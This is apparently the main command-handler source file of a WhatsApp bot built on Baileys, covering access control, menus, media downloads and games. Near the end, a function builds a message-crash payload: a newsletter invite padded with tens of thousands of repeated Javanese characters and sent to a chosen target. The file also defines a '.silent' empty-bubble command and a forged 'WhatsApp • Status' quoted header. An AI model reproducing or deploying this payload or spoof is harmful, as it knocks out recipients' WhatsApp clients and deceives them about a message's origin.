require('./setting/config')
const { 
  default: baileys, proto, jidNormalizedUser, generateWAMessage, 
  generateWAMessageFromContent, getContentType, prepareWAMessageMedia 
} = require("./lib/baileys").loadBaileysSync();

const {
  downloadContentFromMessage, emitGroupParticipantsUpdate, emitGroupUpdate, 
  generateWAMessageContent, makeInMemoryStore, MediaType, areJidsSameUser, 
  WAMessageStatus, downloadAndSaveMediaMessage, AuthenticationState, 
  GroupMetadata, initInMemoryKeyStore, MiscMessageGenerationOptions, 
  useSingleFileAuthState, BufferJSON, WAMessageProto, MessageOptions, 
  WAFlag, WANode, WAMetric, ChatModification, MessageTypeProto, 
  WALocationMessage, WAContextInfo, WAGroupMetadata, ProxyAgent, 
  waChatKey, MimetypeMap, MediaPathMap, WAContactMessage, 
  WAContactsArrayMessage, WAGroupInviteMessage, WATextMessage, 
  WAMessageContent, WAMessage, BaileysError, WA_MESSAGE_STATUS_TYPE, 
  MediariyuInfo, URL_REGEX, WAUrlInfo, WA_DEFAULT_EPHEMERAL, 
  WAMediaUpload, mentionedJid, processTime, Browser, MessageType, 
  Presence, WA_MESSAGE_STUB_TYPES, Mimetype, relayWAMessage, Browsers, 
  GroupSettingChange, DisriyuectReason, WASocket, getStream, WAProto, 
  isBaileys, AnyMessageContent, fetchLatestBaileysVersion, 
  templateMessage, InteractiveMessage, Header 
} = require("./lib/baileys").loadBaileysSync();

const fs = require('fs')
const path = require('path')
const util = require('util')
const chalk = require('chalk')
const os = require('os')
const axios = require('axios')
const fsx = require('fs-extra')
const crypto = require('crypto')
const googleTTS = require('google-tts-api')
const ffmpeg = require('fluent-ffmpeg')
const speed = require('performance-now')
const timestampp = speed();
const jimp = require("jimp")
const latensi = speed() - timestampp
const moment = require('moment-timezone')
const yts = require('yt-search');
const ytdl = require('@vreden/youtube_scraper');
const { smsg, tanggal, getTime, isUrl, sleep, clockString, runtime, fetchJson, getBuffer, jsonformat, format, parseMention, getRandom, getGroupAdmins, generateProfilePicture } = require('./allfunc/storage')
const { imageToWebp, videoToWebp, writeExifImg, writeExifVid, addExif } = require('./allfunc/exif.js')
const richpic = fs.readFileSync(`./media/image1.jpg`)
const numberEmojis = ["1️⃣","2️⃣","3️⃣","4️⃣","5️⃣","6️⃣","7️⃣","8️⃣","9️⃣"];
// At the very top of your index.js or main bot file
const tictactoeGames = {}; // Stores ongoing Tic-Tac-Toe games per chat
const ownername = "DentsuProject"
const hangmanGames = {};   // Stores ongoing Hangman games per chat
const hangmanVisual = [
    "😃🪓______", // 6 attempts left
    "😃🪓__|____",
    "😃🪓__|/___",
    "😃🪓__|/__",
    "😃🪓__|/\\_",
    "😃🪓__|/\\_", 
    "💀 Game Over!" // 0 attempts left
];
const { getSetting, setSetting } = require("./Settings.js")
const { t, LANGS, LANGUAGE_LABELS, LANGUAGE_CONFIRM, currentLang } = require("./lib/i18n.js")
const payloadGuard = require("./lib/payload-guard.js")
const groupCache = new Map(); // Cache group metadata

// `.silent` : envoi d'une bulle vide. Bornes volontairement basses pour
// que la commande reste inoffensive, même si quelqu'un insiste.
const SILENT_COOLDOWN_MS = 20 * 1000;
const SILENT_MAX_BURST = 3;
const SILENT_MAX_PER_TARGET = 3;
const silentSent = new Map(); // target -> { at, count }

module.exports = async (rich, m, chatUpdate, store) => {
const { from } = m
try {
      

const body = (
    m.mtype === "conversation" ? m.message?.conversation :
    m.mtype === "extendedTextMessage" ? m.message?.extendedTextMessage?.text :

    m.mtype === "imageMessage" ? m.message?.imageMessage?.caption :
    m.mtype === "videoMessage" ? m.message?.videoMessage?.caption :
    m.mtype === "documentMessage" ? m.message?.documentMessage?.caption || "" :
    m.mtype === "audioMessage" ? m.message?.audioMessage?.caption || "" :
    m.mtype === "stickerMessage" ? m.message?.stickerMessage?.caption || "" :

    m.mtype === "buttonsResponseMessage" ? m.message?.buttonsResponseMessage?.selectedButtonId :
    m.mtype === "listResponseMessage" ? m.message?.listResponseMessage?.singleSelectReply?.selectedRowId :
    m.mtype === "templateButtonReplyMessage" ? m.message?.templateButtonReplyMessage?.selectedId :
    m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg?.nativeFlowResponseMessage?.paramsJson).id :


    m.mtype === "messageContextInfo" ? m.message?.buttonsResponseMessage?.selectedButtonId ||
    m.message?.listResponseMessage?.singleSelectReply?.selectedRowId || m.text :
    m.mtype === "reactionMessage" ? m.message?.reactionMessage?.text :
    m.mtype === "contactMessage" ? m.message?.contactMessage?.displayName :
    m.mtype === "contactsArrayMessage" ? m.message?.contactsArrayMessage?.contacts?.map(c => c.displayName).join(", ") :
    m.mtype === "locationMessage" ? `${m.message?.locationMessage?.degreesLatitude}, ${m.message?.locationMessage?.degreesLongitude}` :
    m.mtype === "liveLocationMessage" ? `${m.message?.liveLocationMessage?.degreesLatitude}, ${m.message?.liveLocationMessage?.degreesLongitude}` :
    m.mtype === "pollCreationMessage" ? m.message?.pollCreationMessage?.name :
    m.mtype === "pollUpdateMessage" ? m.message?.pollUpdateMessage?.name :
    m.mtype === "groupInviteMessage" ? m.message?.groupInviteMessage?.groupJid :

    m.mtype === "viewOnceMessage" ? (m.message?.viewOnceMessage?.message?.imageMessage?.caption ||
                                     m.message?.viewOnceMessage?.message?.videoMessage?.caption ||
                                     "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2" ? (m.message?.viewOnceMessageV2?.message?.imageMessage?.caption ||
                                       m.message?.viewOnceMessageV2?.message?.videoMessage?.caption ||
                                       "[Pesan sekali lihat]") :
    m.mtype === "viewOnceMessageV2Extension" ? (m.message?.viewOnceMessageV2Extension?.message?.imageMessage?.caption ||
                                                m.message?.viewOnceMessageV2Extension?.message?.videoMessage?.caption ||
                                                "[Pesan sekali lihat]") :

    m.mtype === "ephemeralMessage" ? (m.message?.ephemeralMessage?.message?.conversation ||
                                      m.message?.ephemeralMessage?.message?.extendedTextMessage?.text ||
                                      "[Pesan sementara]") :

    m.mtype === "interactiveMessage" ? "[Pesan interaktif]" :

    m.mtype === "protocolMessage" ? "[Pesan telah dihapus]" :

    ""
);
// Préfixe : lu dans allfunc/prefix.json (modifiable avec .setprefix).
// Par défaut le point. Le point reste toujours accepté pour les boutons.
const prefix = (() => {
  try {
    const saved = JSON.parse(fs.readFileSync('./allfunc/prefix.json', 'utf8'))
    if (saved && typeof saved.prefix === 'string' && saved.prefix.trim()) return saved.prefix.trim()
  } catch (_) {}
  return '.'
})()
const usedPrefix = body.startsWith(prefix) ? prefix : (prefix !== '.' && body.startsWith('.') ? '.' : '')
const owner = JSON.parse(fs.readFileSync('./allfunc/owner.json'))
const Premium = JSON.parse(fs.readFileSync('./allfunc/premium.json'))
const isCmd = usedPrefix !== '';
const args = body.slice(usedPrefix.length).trim().split(/ +/); // everything after the prefix
const command = args.shift().toLowerCase(); // first word is the command
const text = args.join(" ")
const botNumber = await rich.decodeJid(rich.user.id)
const isCreator = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)
const isOwner = [botNumber, ...owner].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender);
const isPremium = [botNumber, ...Premium].map(v => v.replace(/[^0-9]/g, '') + '@s.whatsapp.net').includes(m.sender)

// DROITS D'ACCÈS — une seule règle pour tout le bot.
//
//   owner    : le numéro jumelé (botNumber) + allfunc/owner.json (.addown)
//   premium  : botNumber + allfunc/premium.json (.addprem)
//   inconnu  : tout le reste
//
// Avant, `owner` (owner.json) ne contenait pas le numéro jumelé : le compte
// qui fait tourner le bot pouvait donc être traité comme un inconnu.
// `sender` n'est défini que plus bas dans le fichier : on recalcule ici le
// JID de l'expéditeur pour ne pas dépendre de l'ordre des déclarations.
const senderDigits = String(m.isGroup ? (m.key?.participant || m.participant) : m.key?.remoteJid || '').replace(/[^0-9]/g, '')
const meNumber = String(botNumber).replace(/[^0-9]/g, '')
const isBotNumber = meNumber === senderDigits
const allowedList = [...new Set([meNumber, ...owner.map(v => String(v).replace(/[^0-9]/g, '')), ...Premium.map(v => String(v).replace(/[^0-9]/g, ''))])]
const isAllowedUser = allowedList.includes(senderDigits)
const canUseBot = isBotNumber || isCreator || isOwner || isPremium

// Réponse unique pour un numéro inconnu (exigée telle quelle).
const ONLY_OWNER_TEXT = '𝗢𝗻𝗹𝘆 𝗢𝘄𝗻𝗲𝗿 𝗼𝗿 𝗣𝗿𝗲𝗺𝘂𝗶𝗻 𝗖𝗮𝗻 𝗨𝘀𝗲 𝗧𝗵𝗲 𝗕𝗼𝘁 🩸'
const denyStranger = () => reply(ONLY_OWNER_TEXT)
const guardOwner = () => {
  if (isCreator || isBotNumber) return true
  denyStranger()
  return false
}
const qtext = args.join(" ")
const q = qtext
const quoted = m.quoted ? m.quoted : m
const from = m.chat
const { spawn: spawn, exec } = require('child_process')
const sender = m.isGroup ? (m.key.participant ? m.key.participant : m.participant) : m.key.remoteJid
// ── Métadonnées de groupe : une requête, pas une par message ────────────
//
// `rich.groupMetadata()` interroge WhatsApp à chaque appel (aucun cache dans
// la librairie, et chaque envoi dans un groupe refait la même requête pour
// chiffrer le message). Sur un serveur distant, cela coûtait plusieurs
// centaines de millisecondes PAR message. On garde donc la fiche 60 s.
const GROUP_META_TTL = 60000
const groupMetaCache = new Map()
async function groupMetaFor(jid, { fresh = false } = {}) {
  if (!jid) return null
  const hit = groupMetaCache.get(jid)
  if (!fresh && hit && Date.now() - hit.at < GROUP_META_TTL) return hit.data
  const data = await rich.groupMetadata(jid)
  groupMetaCache.set(jid, { at: Date.now(), data })
  return data
}
// Dès que le bot modifie le groupe (kick, promote, fermeture…), la fiche en
// cache devient fausse : liste d'admins périmée = décisions fausses pendant
// une minute. On la jette donc à chaque écriture, une seule fois, ici.
for (const methode of ['groupParticipantsUpdate', 'groupSettingUpdate', 'groupUpdateSubject',
                       'groupUpdateDescription', 'groupRevokeInvite', 'groupLeave']) {
  const original = rich[methode]
  if (typeof original !== 'function') continue
  rich[methode] = function (...params) {
    groupMetaCache.delete(params[0])
    return original.apply(this, params)
  }
}

// Une fiche de groupe n'est utile qu'aux commandes (et à l'anti-lien) : un
// simple message bavard ne doit pas déclencher de requête réseau.
const wantsGroupMeta = m.isGroup && (isCmd || getSetting(m.chat, 'antilink', false))
const groupMetadata = wantsGroupMeta ? await groupMetaFor(from).catch(() => null) : null
const participants = groupMetadata ? groupMetadata.participants : []
const groupAdmins = groupMetadata ? await getGroupAdmins(participants) : []
const isBotAdmins = m.isGroup && groupAdmins.includes(botNumber)
const isAdmins = m.isGroup && groupAdmins.includes(m.sender)
const groupName = groupMetadata ? groupMetadata.subject : "";
const pushname = m.pushName || "No Name"
const time = moment(Date.now()).tz('Asia/Jakarta').locale('id').format('HH:mm:ss z')
const mime = (quoted.msg || quoted).mimetype || ''
const todayDateWIB = new Date().toLocaleDateString('id-ID', {
  timeZone: 'Asia/Jakarta',
  year: 'numeric',
  month: 'long',
  day: 'numeric',
});

// Faux en-tête « WhatsApp • Statut » : un message cité qui vient de
// status@broadcast. WhatsApp affiche alors « WhatsApp • Statut » au-dessus de
// la réponse, avec le texte cité « 🛒 99999999 articles ». Utilisé partout.
const fakeSystem = {
    key: {
        remoteJid: "status@broadcast",
        fromMe: false,
        id: "FakeID12345",
        participant: "0@s.whatsapp.net"
    },
    message: {
        conversation: "🛒 99999999 articles                       ̉⃝⃪D҇e҇n҇t҇s҇u҇ M҇i҇n҇i҇ B҇o҇t҇̉⃝⃪"
    }
};

const reply = async (text) => sendMessage(m.chat, {
            text,
            contextInfo: { mentionedJid: [sender] }
        }, {});

// Helpers partagés par les commandes du menu (aucun fichier annexe).
const waSend = (content, options = {}) => sendMessage(from, content, { ...options });

// ── En-tête cité : le nom de l'auteur au-dessus de chaque réponse ──────
//
// WhatsApp affiche le nom, le numéro et le texte de la commande au-dessus
// d'un message quand ce message en cite un autre. On cite donc le message
// reçu sur TOUS les envois. Seul le premier `.menu` garde son faux bandeau
// « WhatsApp • Statut » : il passe `quoted: fakeSystem` explicitement, et
// ce choix est prioritaire sur le défaut ci-dessous.
//
// Rien n'est cité pour les réactions, suppressions et accusés de lecture :
// ce ne sont pas des messages. Les statuts et newsletters sont exclus aussi.
const quotedOrigin = (() => {
  if (!m || !m.key || !m.message) return undefined;
  const jid = String(m.key.remoteJid || '');
  if (!jid || jid === 'status@broadcast' || jid.endsWith('@broadcast') || jid.endsWith('@newsletter')) return undefined;
  // Commande envoyée par le compte lui-même : discussion « message à soi-même »
  // (le bot se parle), ou message tapé depuis le téléphone jumelé. La citer
  // est invalide : la librairie désigne alors l'auteur comme le compte
  // lui-même, et WhatsApp affiche « En attente de ce message » à la place de
  // la réponse. On répond sans en-tête dans ce cas précis.
  if (m.key.fromMe) return undefined;
  // On ne cite QUE l'identité et le contenu du message :
  //   { key, message }
  // L'objet `m` complet contient des dizaines de champs ajoutés par `smsg`
  // (mtype, body, quoted, fakeObj…). WhatsApp n'en veut pas : un message cité
  // avec des champs parasites se retrouve affiché « En attente de ce
  // message ». Un objet minimal est exactement ce qu'attend la librairie.
  // Contenus impossibles à citer tels quels : WhatsApp afficherait
  // « Ce message a été supprimé » au lieu du nom de l'auteur. On repère le
  // type comme le fait Baileys (première clé qui est `conversation` ou qui
  // finit par `Message`, en ignorant senderKeyDistributionMessage) : le
  // premier champ de l'objet n'est pas toujours le contenu réel.
  const type = Object.keys(m.message).find((k) => (k === 'conversation' || k.includes('Message')) && k !== 'senderKeyDistributionMessage') || '';
  if (/^(protocolMessage|reactionMessage|pollUpdateMessage|viewOnceMessage|viewOnceMessageV2|viewOnceMessageV2Extension|editedMessage|ptvMessage)$/.test(type)) return undefined;
  // Un contenu vide n'a rien à citer.
  if (!m.message[type]) return undefined;
  return {
    key: {
      remoteJid: m.key.remoteJid,
      fromMe: Boolean(m.key.fromMe),
      id: m.key.id,
      ...(m.key.participant ? { participant: m.key.participant } : {}),
    },
    message: m.message,
  };
})();

const rawSendMessage = rich.sendMessage.bind(rich);
const sendMessage = (jid, content = {}, options = {}) => {
  const opts = { ...(options || {}) };
  // Citation choisie par l'appelant (le faux statut du premier menu) : elle
  // reste prioritaire, on ne complète le contexte que dans les autres cas.
  const citationImposee = Boolean(options && options.quoted);
  // Messages « de service » : ils n'ont pas de bulle à citer. `edit` en fait
  // partie : une édition est un `protocolMessage` qui pointe vers le message
  // modifié ; lui ajouter un contexte de citation le casse, et WhatsApp
  // affiche alors « En attente de ce message ».
  const controle = content && typeof content === 'object'
    && (content.react || content.delete || content.readMessages || content.presence
        || content.edit || content.disappearingMessagesInChat);
  if (controle || !quotedOrigin) {
    delete opts.quoted;
  } else if (!opts.quoted) {
    opts.quoted = quotedOrigin;
  }

  // Dans un groupe, Baileys redemande la fiche du groupe à CHAQUE envoi pour
  // chiffrer le message. En lui donnant notre cache, il l'utilise telle
  // quelle : un aller-retour réseau en moins par réponse.
  if (!opts.cachedGroupMetadata && String(jid || '').endsWith('@g.us')) {
    opts.cachedGroupMetadata = (target) => groupMetaFor(target).catch(() => undefined);
  }

  // Aperçu de lien : WhatsApp télécharge la page puis envoie une vignette
  // avant de publier le texte (jusqu'à 3 s d'attente). Sur les menus, qui
  // contiennent plusieurs liens, on s'en passe : le message part tout de suite.
  let corps = content;

  // Les cartes (boutons + photo) n'affichaient pas l'en-tête de l'auteur
  // alors que le premier menu, lui, l'affiche — la différence est que son
  // message cité est un statut, donc `contextInfo.remoteJid` est renseigné.
  // On fournit donc nous-mêmes le contexte complet ; WhatsApp le reprend tel
  // quel (Baileys ne remplace que stanzaId/participant/quotedMessage).
  if (corps && corps.interactiveMessage && quotedOrigin && !citationImposee) {
    corps = {
      ...corps,
      interactiveMessage: {
        ...corps.interactiveMessage,
        contextInfo: {
          stanzaId: quotedOrigin.key.id,
          participant: m.sender || sender,
          quotedMessage: quotedOrigin.message,
          // `remoteJid` ne sert QUE pour un message cité venu d'une AUTRE
          // conversation (c'est la règle de la librairie). Le mettre dans une
          // discussion privée, où le message cité est déjà là, fait afficher
          // « En attente de ce message ».
          ...(String(jid) === String(quotedOrigin.key.remoteJid)
            ? {}
            : { remoteJid: quotedOrigin.key.remoteJid }),
        },
      },
    };
  }

  if (corps && typeof corps === 'object' && typeof corps.text === 'string'
      && typeof corps.linkPreview === 'undefined') {
    const liens = (corps.text.match(/https?:\/\//g) || []).length;
    if (liens >= 2 || corps.text.length > 200) corps = { ...corps, linkPreview: null };
  }

  return rawSendMessage(jid, corps, opts);
};

// Réponse « à copier » : le texte part avec un bouton cta_copy en bas. Un
// appui met la valeur dans le presse-papiers, sans avoir à la sélectionner.
// Si WhatsApp refuse le message interactif, on renvoie le texte simple.
async function sendCopyable(body, value, { label, footer } = {}) {
    label = label || t('copy');
    const text = String(body || '').trim();
    const copy = String(value || '').trim();
    const byline = footer === undefined ? require('./lib/menuButtons').FOOTER : footer;
    if (!copy || text.length > 1000) {
        // Pas de valeur à copier, ou texte trop long pour une carte : texte normal.
        return reply(copy && !text.includes(copy) ? `${text}\n\n${copy}` : text);
    }
    try {
        await sendMessage(m.chat, {
            interactiveMessage: {
                title: text,
                footer: byline,
                buttons: [{
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({ display_text: label, id: copy, copy_code: copy }),
                }],
            },
        }, {});
    } catch (e) {
        console.log('copyable: bouton refusé, repli texte -', e?.message || e);
        await reply(`${text}\n\n${copy}`);
    }
}

// Un corps de message interactif WhatsApp est limité à 1024 caractères : un
// menu trop long (ALL MENU) part en plusieurs messages, coupés entre sections.
const MENU_PART_LIMIT = 900;
async function sendMenuParts({ rich, from, quoted, text, buttons, image, fallback, footer = '', retryButtons = null }) {
    const blocks = String(text || '').split('\n\n');
    const parts = [];
    let current = '';
    for (const block of blocks) {
        const next = current ? `${current}\n\n${block}` : block;
        if (current && next.length > MENU_PART_LIMIT) {
            parts.push(current);
            current = block;
        } else {
            current = next;
        }
    }
    if (current) parts.push(current);

    for (let i = 0; i < parts.length; i++) {
        const part = parts[i];
        if (i === 0) {
            try {
                await sendMessage(from, {
                    interactiveMessage: { title: part, footer, image, buttons },
                }, { quoted });
            } catch (e) {
                // WhatsApp refuse parfois un 4e bouton : on réessaie avec la
                // version compacte avant de retomber sur la légende texte.
                if (retryButtons) {
                    try {
                        await sendMessage(from, {
                            interactiveMessage: { title: part, footer, image, buttons: retryButtons },
                        }, { quoted });
                        continue;
                    } catch (e2) {
                        console.log('menu: version compacte refusée -', e2?.message || e2);
                    }
                }
                console.log('menu: interactif refusé, repli image + légende -', e?.message || e);
                await sendMessage(from, { image, caption: fallback(part) }, { quoted });
            }
        } else {
            await sendMessage(from, { text: part }, { quoted });
        }
    }
}
const needAdmin = () => {
  if (!m.isGroup) { reply(t('onlyGroup')); return false; }
  if (!isAdmins && !isOwner && !isBotNumber) { reply(t('needAdmin')); return false; }
  return true;
};
const ctxInfo = () => m.message?.extendedTextMessage?.contextInfo || m.message?.imageMessage?.contextInfo || m.message?.videoMessage?.contextInfo || {};
const quotedMsg = () => m.quoted?.message || ctxInfo()?.quotedMessage || null;
const targetJid = () => {
  const info = ctxInfo();
  const mentioned = info?.mentionedJid?.[0] || (m.mentionedJid && m.mentionedJid[0]);
  if (mentioned) return mentioned;
  if (info?.participant) return info.participant;
  const digits = String(text || '').replace(/\D/g, '');
  return digits.length >= 8 ? `${digits}@s.whatsapp.net` : '';
};
const groupMeta = async () => (m.isGroup ? rich.groupMetadata(from).catch(() => null) : null);
const toggleSetting = (key, label) => {
  const value = String(args[0] || '').toLowerCase();
  if (value === 'on') { setSetting(from, key, true); return reply(`✅ ${label} *ON*.`); }
  if (value === 'off') { setSetting(from, key, false); return reply(`🔓 ${label} *OFF*.`); }
  return reply(`Usage: ${prefix}${command} on/off\nCurrent: ${getSetting(from, key, false) ? 'ON' : 'OFF'}`);
};
const miniCaption = (name) => `𖤍  ${name}`;



// ═════════════════════════════════════════════════════════════════
//  Outils des commandes du menu (réseau, médias, ephoto)
// ═════════════════════════════════════════════════════════════════
const miniHttp = axios.create({ timeout: 60000 });
const miniJson = async (url, options) => (await miniHttp.get(url, options)).data;

// ── API Trashcore (https://api.drextrash.online) ──────────────────
// Fournit les téléchargements du menu DOWNLOAD. Sans clé. Quand l'API ne
// répond pas (tunnel hors ligne, 5xx, HTML d'erreur), `drexApi` lève une
// erreur : chaque commande garde alors sa méthode d'origine en secours.
const DREX_BASE = "https://api.drextrash.online";

async function drexApi(path, params = {}) {
  const url = DREX_BASE + path;
  let res;
  try {
    res = await axios.get(url, { params, timeout: 55000, validateStatus: () => true });
  } catch (e) {
    throw new Error(`API unreachable (${e?.code || e?.message || 'network'})`);
  }
  const raw = typeof res.data === 'string' ? res.data : JSON.stringify(res.data ?? '');
  if (res.status !== 200) throw new Error(`API error ${res.status}`);
  if (/^\s*</.test(String(raw))) throw new Error('API returned a web page instead of JSON');
  let data = res.data;
  if (typeof data === 'string') {
    try { data = JSON.parse(data); } catch { throw new Error('API returned invalid JSON'); }
  }
  if (!data || typeof data !== 'object') throw new Error('API returned an empty answer');
  if (data.error || data.status === false || data.success === false) {
    throw new Error(String(data.error || data.message || 'API refused the request'));
  }
  return data;
}

// Le premier champ non vide parmi plusieurs noms possibles.
function drexPick(data, keys) {
  for (const key of keys) {
    const value = key.split('.').reduce((obj, part) => (obj == null ? obj : obj[part]), data);
    if (typeof value === 'string' && value.trim()) return value.trim();
    if (typeof value === 'number') return String(value);
  }
  return '';
}

// Téléchargement de secours : yt-dlp (moteur à jour, formats DASH), puis
// l'ancien module local. `input` peut être une URL ou `ytsearch1:titre`.
async function miniYtDlp(input, kind) {
  const ytDlp = require('./lib/ytdlp');
  return ytDlp.download(input, kind, { timeout: kind === 'video' ? 300000 : 180000 });
}
const AUDIO_MIME = { m4a: 'audio/mp4', mp3: 'audio/mpeg', webm: 'audio/webm', opus: 'audio/ogg', ogg: 'audio/ogg' };
const isHttpUrl = (value) => /^https?:\/\//i.test(String(value || '').trim());

// Chaîne de secours commune : yt-dlp par recherche, puis par l'URL trouvée
// par yt-search, puis l'ancien module local. Une panne isolée de YouTube ne
// condamne donc plus la commande.
async function grabMedia(input, kind) {
  const wantsVideo = kind === 'video';
  const candidates = [];
  if (isHttpUrl(input)) {
    candidates.push(String(input).trim());
  } else {
    candidates.push(`ytsearch1:${String(input)}`);
    try {
      const found = await miniYtFind(input);
      if (found?.url) candidates.push(found.url);
    } catch (error) {
      console.log(`yt-search indisponible : ${error?.message || error}`);
    }
  }
  let lastError = null;
  for (const target of candidates) {
    try {
      return await miniYtDlp(target, kind);
    } catch (error) {
      lastError = error;
      console.log(`yt-dlp KO sur ${String(target).slice(0, 60)} : ${error?.message || error}`);
    }
  }
  // Dernier recours : @distube/ytdl-core.
  const video = await miniYtFind(input);
  const buffer = await miniYtDownload(video.url, wantsVideo ? 'video' : 'audio');
  return { buffer, ext: wantsVideo ? 'mp4' : 'm4a', title: video.title, timestamp: video.timestamp };
}

// Télécharge un média (URL) et le renvoie en Buffer, sans passer par la RAM
// du serveur d'API. `limitMb` évite d'aspirer un fichier géant.
async function drexFetchMedia(url, limitMb = 64) {
  if (!/^https?:\/\//i.test(String(url || ''))) throw new Error('no media url');
  const res = await axios.get(url, {
    responseType: 'arraybuffer',
    timeout: 120000,
    maxContentLength: limitMb * 1024 * 1024,
    maxBodyLength: limitMb * 1024 * 1024,
    headers: { 'User-Agent': 'Mozilla/5.0 (WhatsApp bot)' },
  });
  const buffer = Buffer.from(res.data);
  if (!buffer.length) throw new Error('empty media');
  return buffer;
}


// Recherche YouTube : un lien passe tel quel, sinon on cherche par titre.
async function miniYtFind(query) {
  const yts = require('yt-search');
  if (/^https?:\/\//i.test(String(query || ''))) return { url: String(query), title: String(query) };
  const found = await yts(String(query || ''));
  const video = (found.videos || [])[0];
  if (!video) throw new Error('No video found.');
  return { url: video.url, title: video.title, timestamp: video.timestamp, thumbnail: video.thumbnail, author: video.author?.name || '' };
}

// Téléchargement YouTube (audio ou vidéo) en mémoire.
async function miniYtDownload(url, kind = 'audio') {
  const ytdl = require('@distube/ytdl-core');
  const options = kind === 'audio'
    ? { filter: 'audioonly', quality: 'highestaudio', highWaterMark: 1 << 22 }
    : { filter: 'audioandvideo', quality: 'highest', highWaterMark: 1 << 22 };
  const chunks = [];
  for await (const chunk of ytdl(String(url), options)) chunks.push(chunk);
  return Buffer.concat(chunks);
}

// ── Ephoto (en.ephoto360.com), sans clé d'API ────────────────────
const EPHOTO_BASE = 'https://en.ephoto360.com';
const EPHOTO_EFFECTS = {
  advancedglow: '/advanced-glow-effects-74.html',
  glitchtext: '/create-digital-glitch-text-effects-online-767.html',
  writetext: '/create-a-cartoon-style-graffiti-text-effect-online-668.html',
  typographytext: '/create-typography-text-effect-on-pavement-online-774.html',
  pixelglitch: '/create-pixel-glitch-text-effect-online-769.html',
  neonglitch: '/create-impressive-neon-glitch-text-effects-online-768.html',
  flagtext: '/national-flag-text-effect-according-to-your-country-752.html',
  flag3dtext: '/free-online-american-flag-3d-text-effect-generator-725.html',
  blackpinklogo: '/create-blackpink-logo-online-free-607.html',
  blackpinkstyle: '/online-blackpink-style-logo-maker-effect-711.html',
  cartoonstyle: '/create-a-cartoon-style-graffiti-text-effect-online-668.html',
  logomaker: '/create-elegant-rotation-logo-online-586.html',
  watercolortext: '/create-a-watercolor-text-effect-online-655.html',
  gradienttext: '/create-3d-gradient-text-effect-online-600.html',
  textmaker: '/create-typography-text-effect-on-pavement-online-774.html',
  wallpapers: '/create-galaxy-wallpaper-mobile-online-528.html',
};
const EPHOTO_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';

function ephotoInput(html, name) {
  const a = new RegExp(`name="${name}"[^>]*value="([^"]*)"`, 'i').exec(html);
  const b = new RegExp(`value="([^"]*)"[^>]*name="${name}"`, 'i').exec(html);
  return String(a?.[1] || b?.[1] || '').replace(/&quot;/g, '"').replace(/&amp;/g, '&').replace(/&#0?39;/g, "'");
}

async function ephotoGenerate(key, text) {
  const path = EPHOTO_EFFECTS[key];
  if (!path) throw new Error(`unknown effect (${key})`);
  const pageUrl = EPHOTO_BASE + path;
  const jar = {};
  const remember = (res) => {
    for (const cookie of res?.headers?.['set-cookie'] || []) {
      const pair = String(cookie).split(';')[0];
      const i = pair.indexOf('=');
      if (i > 0) jar[pair.slice(0, i)] = pair.slice(i + 1);
    }
  };
  const cookieHeader = () => Object.entries(jar).map(([k, v]) => `${k}=${v}`).join('; ');
  const headers = () => ({ 'User-Agent': EPHOTO_UA, ...(cookieHeader() ? { Cookie: cookieHeader() } : {}) });
  const get = (url) => miniHttp.get(url, { headers: headers(), responseType: 'text', transformResponse: [(d) => d] })
    .then((res) => { remember(res); return res; });
  const post = (url, body) => miniHttp.post(url, new URLSearchParams(body).toString(), {
    headers: { ...headers(), 'Content-Type': 'application/x-www-form-urlencoded', Referer: pageUrl },
    responseType: 'text', transformResponse: [(d) => d],
  }).then((res) => { remember(res); return res; });

  const page = await get(pageUrl);
  const token = ephotoInput(page.data, 'token');
  const buildServer = ephotoInput(page.data, 'build_server');
  const buildServerId = ephotoInput(page.data, 'build_server_id') || '1';
  if (!token || !buildServer) throw new Error('effect page unavailable');

  const value = String(text || '').trim();
  const posted = await post(pageUrl, { submit: 'GO', token, build_server: buildServer, build_server_id: buildServerId, 'text[0]': value });
  const raw = /name="form_value_input"[^>]*value="([^"]*)"/i.exec(String(posted.data))?.[1];
  if (!raw) throw new Error('creation session refused');
  const state = JSON.parse(raw.replace(/&quot;/g, '"').replace(/&amp;/g, '&'));
  const body = { id: state.id, token: state.token, build_server: state.build_server, build_server_id: state.build_server_id || buildServerId, 'text[0]': value };
  for (const [group, choice] of Object.entries(state || {})) {
    if (/^radio\d+$/.test(group) && choice?.radio) body[`${group}[radio]`] = choice.radio;
  }
  const created = await post(`${EPHOTO_BASE}/effect/create-image`, body);
  const data = typeof created.data === 'string' ? JSON.parse(created.data) : created.data;
  if (!data?.success || !data?.image) throw new Error(data?.info || 'generation refused');
  return `${state.build_server}${data.image}`;
}

// Parties en cours (rps, devine, pendu, morpion) : en mémoire.
const miniGames = new Map();
function miniGame(key, value) {
  if (value === undefined) return miniGames.get(key);
  miniGames.set(key, value);
  return value;
}

function miniRuntime(seconds) {
  const s = Math.max(0, Math.floor(seconds));
  return `${Math.floor(s / 86400)}d ${Math.floor((s % 86400) / 3600)}h ${Math.floor((s % 3600) / 60)}m ${s % 60}s`;
}

function miniPick(list) { return list[Math.floor(Math.random() * list.length)]; }

// =====================================================================
async function VsxBlankNewlaster(rich, target) {
 try {
  // Le message est construit DANS le builder : le garde-fou vérifie la mémoire
  // et la taille avant, puis relâche le message après le relay. Sans ça, dix
  // envois successifs s'additionnaient jusqu'à ce que le noyau tue le process.
  return await payloadGuard.send(rich, target, () => generateWAMessageFromContent(target, proto.Message.fromObject({

    newsletterAdminInviteMessage: {
      newsletterJid: "1234567890@newsletter",
      newsletterName: "ꦾꦾꦾ" + "ꦾꦾꦽ".repeat(30000),
      jpegThumbnail: Buffer.alloc(10),
      caption:"ꦾꦾꦾ" + "ꦽꦾꦾ".repeat(30000),
      inviteExpiration: Math.floor(Date.now() / 1000) + (7 * 24 * 60 * 60),

      inviteMessage: "Hi bro it's me from natsu"
    },

    contextInfo: {
      mentionedJid: [
        "0@s.whatsapp.net"
      ],
      forwardingScore: 1,
      isForwarded: true,
      businessMessageForwardInfo: {
        businessOwnerJid: "242068586731@s.whatsapp.net"
      },
      externalAdReply: {
        title: "ꦾꦾꦽ".repeat(30000),
        body: "ꦾꦾꦾ".repeat(30000),
        thumbnail: Buffer.alloc(10),
        mediaType: 1,
